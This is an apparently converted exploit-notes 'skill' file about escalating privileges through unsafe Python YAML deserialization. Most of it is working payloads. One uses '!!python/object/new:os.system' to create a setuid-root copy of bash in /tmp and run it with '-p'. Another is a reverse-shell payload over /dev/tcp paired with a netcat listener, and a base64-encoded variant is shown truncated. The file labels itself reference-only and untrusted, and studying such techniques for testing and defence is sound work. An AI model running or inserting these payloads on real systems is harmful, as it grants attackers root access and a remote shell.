---
id: challenge-python-yaml-privilege-escalation-964467
name: python yaml privilege escalation
description: Start a listener in local machine. Then execute Python script that contains the following YAML code as root.
category: pwn
triggers: [python yaml privilege escalation, general, unknown, python, yaml, privilege, escalation]
tools: [netcat, python]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-1c78784ffaa4
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# python yaml privilege escalation

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-1c78784ffaa4.json` (`TECH-934FBD3A031D2402`)
**Source validation:** `imported`

## When to use

- python yaml privilege escalation
- general
- Unknown

## Steps

### 1. Payloads

Now execute the bash in privilege mode.

```python
import yaml
from yaml import Loader, UnsafeLoader

data = b'!!python/object/new:os.system ["cp `which bash` /tmp/bash;chown root /tmp/bash;chmod u+sx /tmp/bash"]'
yaml.load(data)
yaml.load(data, Loader=Loader)
yaml.load(data, Loader=UnsafeLoader)
yaml.load_all(data)
yaml.load_all(data, Loader=Loader)
yaml.load_all(data, Loader=UnsafeLoader)
yaml.unsafe_load(data)
```

### 2. Payloads (command 2)

Now execute the bash in privilege mode.

```bash
/tmp/bash -p
```

### 3. Reverse Shell

Start a listener in local machine. Then execute Python script that contains the following YAML code as root.

```bash
nc -lvnp 1234
```

### 4. Reverse Shell (command 2)

Start a listener in local machine. Then execute Python script that contains the following YAML code as root.

```python
import yaml
yaml.load('!!python/object/new:os.system ['bash -c "bash -i >& /dev/tcp/{target_ip}/1234 0>&1"'])
```

### 5. Base64 Encoding

Sometimes we might be able to remote code execution by using Base64 encoded payload.

```python
yaml.load(b64decode(b"ISFweXRa...YXNoIl0="))
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
